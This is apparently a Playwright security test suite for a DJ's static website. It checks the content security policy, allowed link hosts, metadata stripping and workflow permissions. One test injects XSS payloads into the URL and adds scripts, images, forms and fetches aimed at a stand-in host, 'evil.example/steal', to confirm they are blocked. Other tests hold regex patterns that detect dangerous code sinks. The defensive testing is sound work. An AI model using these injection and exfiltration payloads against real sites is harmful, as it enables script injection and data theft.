import { test, expect } from '@playwright/test';
import { execFileSync } from 'node:child_process';
import { readFileSync } from 'node:fs';
import { everyPage, fileFor, read, root } from './site.js';

const policy = "default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self'; font-src 'self'; media-src 'self'; frame-src https://w.soundcloud.com; base-uri 'none'; form-action 'none'";
const kitPolicy = "default-src 'none'; style-src 'unsafe-inline'; img-src 'self'; font-src 'self'; base-uri 'none'; form-action 'none'";

// The only sites this one may link to. Add a new one here on purpose, never to quiet a surprise.
const linkedSites = new Set(['champsdj.com', 'www.champsentertainment.com', 'matthewsburns.com', 'www.edcdiscordmusicnight.live',
  'soundcloud.com', 'open.spotify.com', 'champsdj.bandcamp.com', 'www.youtube.com', 'youtube.com', 'www.twitch.tv', 'twitch.tv',
  'www.instagram.com', 'instagram.com', 'ig.me', 'www.tiktok.com', 'tiktok.com', 'www.facebook.com', 'facebook.com', 'bsky.app', 'discord.gg']);

const tracked = execFileSync('git', ['ls-files', '-co', '--exclude-standard', '-z'], { cwd: root, encoding: 'utf8' }).split('\0').filter(Boolean);

test('every HTML file is one the tests know about', () => {
  const html = tracked.filter((f) => /\.x?html?$|\.svg$/i.test(f)).sort();
  expect(html).toEqual([...everyPage.map(fileFor), 'files/press-kit-source.html'].sort());
});

for (const file of [...everyPage.map(fileFor), 'files/press-kit-source.html']) {
  test(`${file} has nothing injected`, async ({ page }) => {
    // Reads the file as plain data: nothing in it runs or loads.
    const found = await page.evaluate((html) => {
      const doc = new DOMParser().parseFromString(html, 'text/html');
      const all = [...doc.querySelectorAll('*')];
      const urls = all.flatMap((e) => ['href', 'src', 'action', 'formaction', 'poster', 'data', 'srcset', 'ping'].filter((a) => e.hasAttribute(a)).map((a) => [e.localName, a, e.getAttribute(a)]));
      return {
        policies: [...doc.querySelectorAll('meta[http-equiv]')].map((m) => [m.httpEquiv, m.content]),
        policyIsFirst: doc.head.children[1]?.httpEquiv === 'Content-Security-Policy',
        scripts: [...doc.scripts].filter((s) => s.type !== 'application/ld+json').map((s) => s.getAttribute('src') ?? 'inline script'),
        handlers: all.flatMap((e) => e.getAttributeNames().filter((n) => n.startsWith('on')).map((n) => `${e.localName} ${n}`)),
        banned: all.filter((e) => e.matches('base, object, embed, form, input, applet, frame')).map((e) => e.localName),
        frames: [...doc.querySelectorAll('iframe')].map((f) => [f.getAttribute('src'), f.getAttribute('sandbox')]),
        urls,
      };
    }, read(file));

    const isKit = file.startsWith('files/');
    expect(found.policies).toEqual([['Content-Security-Policy', isKit ? kitPolicy : policy]]);
    expect(found.policyIsFirst, 'the policy only protects what comes after it').toBe(true);
    expect(found.scripts).toEqual(file === 'index.html' ? ['/hero.js'] : []);
    expect(found.handlers).toEqual([]);
    expect(found.banned).toEqual([]);
    for (const [src, sandbox] of found.frames) {
      expect(src).toMatch(/^https:\/\/w\.soundcloud\.com\/player\/\?url=https%3A\/\/api\.soundcloud\.com\/(tracks|playlists)\/\d+&/);
      expect(sandbox).toBe('allow-scripts allow-same-origin allow-popups allow-popups-to-escape-sandbox');
    }
    for (const [tag, attr, value] of found.urls) {
      const what = `${tag} ${attr}="${value}"`;
      if (tag === 'iframe') continue;
      if (tag === 'a' || (tag === 'link' && attr === 'href' && value.startsWith('https://champsdj.com/'))) {
        if (/^(\/(?!\/)|#)/.test(value)) continue;
        expect(value, what).toMatch(/^(https:\/\/|mailto:champs@champsentertainment\.com|tel:\+14122193134$)/);
        if (value.startsWith('https:')) expect([...linkedSites], what).toContain(new URL(value).hostname);
      } else {
        expect(value, `${what} must be a file on this site`).toMatch(/^\/(?!\/)/);
      }
    }
  });
}

test('scripts and styles stay simple and local', () => {
  expect(tracked.filter((f) => /\.m?js$/.test(f) && !f.startsWith('tests/')).sort()).toEqual(['hero.js', 'playwright.config.js']);
  expect(read('hero.js')).not.toMatch(/innerHTML|outerHTML|insertAdjacent|document\.write|eval|Function\(|location|cookie|Storage|fetch|XMLHttp|import|https?:|atob|fromCharCode/);
  expect(read('styles.css')).not.toMatch(/@import|url\(\s*["']?(?!["']?\/fonts\/)/);
});

for (const path of everyPage) {
  test(`${path} blocks injected code`, async ({ page, context, baseURL }) => {
    const escaped = [];
    await context.route((url) => !url.href.startsWith(baseURL), (route) => {
      if (!route.request().url().startsWith('https://w.soundcloud.com/')) escaped.push(route.request().url());
      return route.fulfill({ contentType: 'text/javascript', body: 'window.hacked = "remote script"' });
    });
    await page.goto(`${path}?q=<script>window.hacked=1</script>#<img src=x onerror=window.hacked=1>`);
    const blocked = await page.evaluate(async () => {
      const seen = new Set();
      document.addEventListener('securitypolicyviolation', (e) => seen.add(e.effectiveDirective));
      const add = (tag, props) => document.body.appendChild(Object.assign(document.createElement(tag), props));
      add('script', { textContent: 'window.hacked = "inline script"' });
      add('script', { src: 'https://evil.example/x.js' });
      add('div', { innerHTML: '<img src="/missing.png" onerror="window.hacked = \'handler\'">' });
      add('img', { src: 'https://evil.example/steal.png' });
      add('iframe', { src: 'https://evil.example/login' });
      add('base', { href: 'https://evil.example/' });
      add('form', { action: 'https://evil.example/', method: 'post' }).submit();
      await fetch('https://evil.example/steal').catch(() => {});
      await new Promise((r) => setTimeout(r, 500));
      return [...seen].sort();
    });
    expect(await page.evaluate(() => window.hacked)).toBeUndefined();
    expect(escaped).toEqual([]);
    expect(blocked).toEqual(['base-uri', 'connect-src', 'form-action', 'frame-src', 'img-src', 'script-src-attr', 'script-src-elem']);
  });
}

test('photos and video carry no hidden camera or location details', () => {
  for (const file of tracked.filter((f) => /\.(jpe?g|png|webp|mp4)$/i.test(f))) {
    expect(readFileSync(root + file, 'latin1').match(/Exif\0\0|eXIf|GPSLatitude|xmpmeta|\xa9xyz/)?.[0], file).toBeUndefined();
  }
});

test('the press kit PDF has no scripts, attachments or auto-run actions', () => {
  for (const file of tracked.filter((f) => f.endsWith('.pdf'))) {
    expect(readFileSync(root + file, 'latin1').match(/\/(JavaScript|JS|Launch|OpenAction|EmbeddedFile|AA)\b/)?.[0], file).toBeUndefined();
  }
});

test('the domain and automations are what they should be', () => {
  expect(read('CNAME').trim()).toBe('champsdj.com');
  for (const file of tracked.filter((f) => f.startsWith('.github/'))) {
    const text = read(file);
    expect(text, `${file} permissions`).toMatch(/^permissions:\n {2}contents: read$/m);
    expect(text, file).not.toMatch(/pull_request_target|: write|secrets\.[A-Z]|\$\{\{/);
    for (const [, action] of text.matchAll(/uses:\s*(\S+)/g)) expect(action, `${file} actions are pinned`).toMatch(/^actions\/[\w-]+@[0-9a-f]{40}$/);
  }
});
